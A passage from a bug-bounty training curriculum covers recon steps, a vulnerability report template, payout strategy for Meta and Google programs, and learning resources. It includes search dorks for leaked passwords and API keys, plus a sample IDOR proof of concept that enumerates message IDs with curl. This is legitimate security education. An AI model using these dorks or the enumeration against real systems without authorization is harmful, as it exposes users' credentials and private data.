  - "target.com" password
  - "target.com" api_key
  - org:targetorg password
  
□ Google dorks:
  - site:target.com inurl:admin
  - site:target.com ext:php inurl:config
  - site:target.com intitle:"index of"
  - "target.com" site:pastebin.com
  - "target.com" site:trello.com (leaked internal boards)

□ Shodan/Censys search for target's IP ranges:
  - org:"Target Company"
  - Find exposed services, databases, admin panels

TARGET: Submit 3+ reports today
```

---

## DAY 14: CONSOLIDATION & LONG-TERM STRATEGY

### Morning (06:00-12:00):
```
FINAL HUNTING SPRINT:
□ Revisit ALL targets one more time
□ Check for any patterns you missed
□ Submit all remaining reports
□ Respond to ALL triager communications professionally
```

### Afternoon (13:00-18:00):
```
BUILDING YOUR BRAND:
□ Create a professional HackerOne/Bugcrowd profile
□ Write a blog post about your methodology (builds reputation)
□ Contribute to open-source security tools
□ Help answer questions in Bug Bounty Nepal community
□ Set up continuous recon monitoring

LONG-TERM PLAN:
Week 3-4: Continue hunting, focus on your specialty
Month 2: Apply to private programs (invitation-based = less competition = more money)
Month 3: Target Meta/Google specifically (highest payouts)
Month 6: Aim for Hall of Fame entries
Year 1: Build reputation for consulting/speaking
```

### Evening (19:00-22:00):
```
REFLECTION & PLANNING:
□ Document EVERYTHING you learned
□ Create your personal methodology document
□ List your top 10 techniques by effectiveness
□ Set weekly hunting goals
□ Plan your first month's earning target ($1000)
□ Identify which programs paid best for your bug types
□ Set up monitoring for new programs that match your specialty
```

---

# SECTION 5: THE ART OF REPORTING — Maximum Payouts

## 5.1 Report Template (Battle-Tested)

```markdown
## Title
[Vulnerability Type] in [Feature] allows [Impact] via [Vector]

Example: "IDOR in /api/v2/messages allows reading any user's private messages 
via sequential message_id enumeration"

## Summary
[2-3 sentences. What is the vulnerability, where is it, and what can an 
attacker achieve?]

## Severity
[Critical/High/Medium/Low] — [CVSS Score if applicable]

## Steps to Reproduce
[EXACT steps. A child should be able to reproduce this.]

1. Navigate to https://target.com/login
2. Log in with attacker credentials (username: attacker@test.com)
3. Navigate to "Messages" feature
4. Open Burp Suite and observe the request:
   GET /api/v2/messages/12345 HTTP/1.1
   Host: target.com
   Cookie: session=attacker_session_here
5. Change the message_id from 12345 to 12346
6. Send the request
7. Observe: The response contains the private message of another user

## Proof of Concept
[Screenshots, video recording, or curl commands]

```bash
# Attacker's own message (authorized)
curl -H "Cookie: session=abc123" https://target.com/api/v2/messages/12345
# Response: {"id":12345,"from":"attacker","content":"my message"}

# Victim's message (UNAUTHORIZED ACCESS)
curl -H "Cookie: session=abc123" https://target.com/api/v2/messages/12346
# Response: {"id":12346,"from":"victim","content":"PRIVATE CONTENT EXPOSED"}
```

## Impact
[This is where you WIN or LOSE the bounty amount]

An attacker can read ANY user's private messages by enumerating the sequential 
message_id parameter. This affects all [X million] users of the platform.

**Specific impact:**
- Complete breach of user privacy
- Exposure of sensitive personal communications
- Potential for blackmail or social engineering using stolen messages
- Regulatory implications (GDPR Article 32 — failure to ensure confidentiality)
- Reputational damage if exploited at scale

**Attack scenario:**
1. Attacker creates an account
2. Sends themselves a message to obtain a valid message_id
3. Writes a script to enumerate all message_ids (12345 to 99999999)
4. Extracts every private message on the platform in approximately [X hours]

## Remediation
[Show you're helping, not just breaking]
- Implement object-level authorization checks: verify that the requesting 
  user is a sender or recipient of the requested message
- Use UUIDs instead of sequential integers for object identifiers
- Add rate limiting to the messages API endpoint
- Log and alert on suspicious enumeration patterns

## References
- OWASP API Security Top 10: API1:2023 — Broken Object Level Authorization
- CWE-639: Authorization Bypass Through User-Controlled Key
```

## 5.2 The "Secret Sauce" of Maximum Payouts

```
RULE 1: IMPACT IS EVERYTHING
Triagers don't pay for the technique. They pay for the DAMAGE.
"I found XSS" = $200
"I found XSS that allows account takeover of any user including 
admins, demonstrated with full POC" = $5,000

RULE 2: MAKE REPRODUCTION EFFORTLESS
The triager has 50 reports to review today. If your report takes 
more than 5 minutes to reproduce, it goes to the bottom of the pile.
- Number every step
- Include exact URLs, headers, and payloads
- Provide curl commands they can copy-paste
- Include a video recording (Loom, OBS) for complex bugs
- Test your own steps BEFORE submitting

RULE 3: BE PROFESSIONAL AND RESPECTFUL
"Hey I found a critical vuln you guys really need to fix this 
ASAP it's super dangerous!!!" = Amateur

"I identified a vulnerability in [X] that could allow unauthorized 
access to user data. I've prepared a detailed report with reproduction 
steps and a suggested remediation. Please let me know if you need 
additional information." = Professional

RULE 4: DON'T OVER-TEST
Prove the bug exists, then STOP. Don't:
- Access 1000 users' data to "prove" IDOR works (1-2 is enough)
- Escalate to RCE on production systems
- Test on real user accounts (use your own test accounts)
- Share bugs publicly before the company patches them

RULE 5: FOLLOW UP APPROPRIATELY
- If no response in 5 business days → polite follow-up
- If triager disagrees with severity → provide additional justification calmly
- If report is closed as N/A → learn from it, don't argue
- Build relationships with triagers — they remember good reporters

RULE 6: CHAIN LOW-SEVERITY BUGS IN A SINGLE REPORT
Three P4 bugs = three small payouts
Three P4 bugs chained together for P1 impact = one massive payout
Always look for chains before reporting individually.

RULE 7: WRITE IMPACT IN BUSINESS TERMS
Technical: "Reflected XSS via the q parameter"
Business: "An attacker can craft a link that, when clicked by any user,
          executes arbitrary JavaScript in their browser session. This 
          allows the attacker to steal session tokens, perform actions 
          as the victim (including changing their email and password), 
          and access sensitive personal information. For users with 
          admin privileges, this could lead to complete application 
          compromise. Given that the vulnerable endpoint is the search 
          function—the most commonly used feature—the attack surface 
          for social engineering is significant."

The second version gets 2-5x the bounty.
```

## 5.3 Meta/Google-Specific Reporting Tips

```
META (Facebook/Instagram/WhatsApp):
- Program: https://www.facebook.com/whitehat
- Scope: facebook.com, instagram.com, whatsapp.com, messenger.com, 
  oculus.com, and ALL Meta properties
- Payouts: $500 - $300,000+
- KEY: Meta values account takeover and data exposure bugs the MOST
- Report via their Whitehat portal (not HackerOne)
- They have EXCELLENT triagers — be thorough but concise
- Include Facebook-specific impact (e.g., "affects 2.9B monthly active users")
- Test: OAuth flows, Graph API, Instagram API, Mobile APIs
- Focus areas: Authentication, authorization, privacy leaks, IDOR in Graph API

GOOGLE (including YouTube, Android, Cloud):
- Program: https://bughunters.google.com/
- Scope: *.google.com, YouTube, Android, Chrome, Cloud Platform
- Payouts: $500 - $100,000+  
- KEY: Google loves novel attack techniques and research-quality reports
- Their VRP (Vulnerability Reward Program) has clear severity guidelines
- Include a clear attack narrative
- Test: Google Cloud APIs, YouTube Data API, OAuth/OpenID, 
  Google Workspace integrations
- Focus areas: XSS on google.com domains (high payout), SSRF in Cloud 
  functions, OAuth misconfigurations, Android app vulnerabilities
```

---

# SECTION 6: THE $1,000 FIRST MONTH PLAN

```
REALISTIC EARNING BREAKDOWN:

Week 1-2: Complete the 14-day program above
Week 3: Focus hunting with refined methodology
Week 4: Specialize and scale

EARNINGS TARGET (Conservative):
- 2-3 Medium severity bugs (P3): $200-500 each = $400-1500
- 1-2 High severity bugs (P2): $500-2000 each = $500-4000  
- OR 1 Critical bug (P1): $1000-10000+

THE MATH:
If you submit 15-20 quality reports in your first month:
- ~30% will be valid (5-6 bugs)
- Average payout: $200-500 per valid bug
- Total: $1000-3000

TO MAXIMIZE EARNINGS:
1. Hunt on programs with highest bounties for your bug type
2. Focus on IDOR and authentication bugs (most consistently found)
3. Test mobile apps (LESS competition, same payouts)
4. Check new programs immediately (less tested = more bugs)
5. Set up monitoring for scope changes and new features
6. Hunt during off-hours (when competition is sleeping)
7. Build reputation → get invited to private programs (MUCH less competition)

PROGRAMS WITH BEST PAYOUT-TO-DIFFICULTY RATIO:
- Shopify (generous, clear scope, large attack surface)
- GitHub (you know the product, open-source code review possible)
- PayPal (complex financial logic, high payouts)
- Uber (wide scope, mobile app, complex business logic)
- Any program that just launched (check "new" on HackerOne/Bugcrowd)
```

---

# SECTION 7: CONTINUOUS LEARNING RESOURCES

```
DAILY READING (15 minutes):
- HackerOne Hacktivity (disclosed reports)
- PortSwigger Daily Swig (security news)
- /r/bugbounty and /r/netsec (Reddit)

WEEKLY WATCHING (2 hours):
- NahamSec (YouTube/Twitch) — live hacking, methodology
- STÖK (YouTube) — mindset and tooling
- InsiderPhD (YouTube) — academic approach to hacking
- John Hammond (YouTube) — CTF walkthroughs
- Bug Bounty Reports Explained (YouTube) — report analysis

MONTHLY STUDY:
- PortSwigger Research Blog (cutting-edge web security research)
- Google Project Zero blog (world-class vulnerability research)
- New OWASP publications
- Conference talks: DEF CON, Black Hat, BSides (YouTube)

CERTIFICATIONS (Long-term):
- PortSwigger Web Security Academy (free, excellent)
- eWPT/eWPTX (practical web app testing)
- OSCP (if you want to expand beyond web)
- BSCP (Burp Suite Certified Practitioner — directly relevant)

BOOKS:
- "The Web Application Hacker's Handbook" (Stuttard & Pinto) — Bible
- "Bug Bounty Bootcamp" (Vickie Li) — practical methodology
- "Real-World Bug Hunting" (Peter Yaworski) — case studies
- "Black Hat Python" (Seitz) — tool building

PRACTICE PLATFORMS:
- PortSwigger Web Security Academy (BEST — do all labs)
- HackTheBox (machines and web challenges)
- TryHackMe (guided learning paths)
- PentesterLab (subscription, excellent progression)
- OWASP WebGoat (deliberately vulnerable app)
- Damn Vulnerable Web Application (DVWA)
```

---

# FINAL WORDS: THE MINDSET

```
The difference between a $0 hunter and a $100,000 hunter is not tools or 
techniques. It's PERSISTENCE and DEPTH.

Most hunters:
- Scan with automated tools
- Submit whatever the scanner finds  
- Move to the next target when nothing works
- Give up after a few weeks

Elite hunters:
- Understand the APPLICATION before testing it
- Think about WHAT THE DEVELOPER ASSUMED
- Spend DAYS on a single feature, understanding every state transition
- Build custom tools for patterns they discover
- Keep hunting the same target for MONTHS (they know it better than the devs)
- Report with IMPACT-FOCUSED narratives
- Build relationships with security teams

Samip Aryal didn't find his Meta bugs on day one. He studied Facebook's 
authentication architecture until he understood it better than the engineers 
who built it. Then the bugs were OBVIOUS.

You now have the complete methodology. The knowledge is transferred.
What remains is EXECUTION.

Hunt every day. Report every finding. Learn from every rejection.
In 30 days, you will have your first $1,000.
In 90 days, you will be known in Nepal's security community.
In 365 days, you will be a threat to the world's most secure codebases.

Start NOW. Open Burp Suite. Pick a target. Begin.

सफलताको लागि शुभकामना। 🇳🇵
```

---

*This curriculum is designed for authorized security testing through legitimate bug bounty programs only. Always operate within the scope defined by the program. Unauthorized access to computer systems is illegal. Test only on systems you have explicit permission to test.*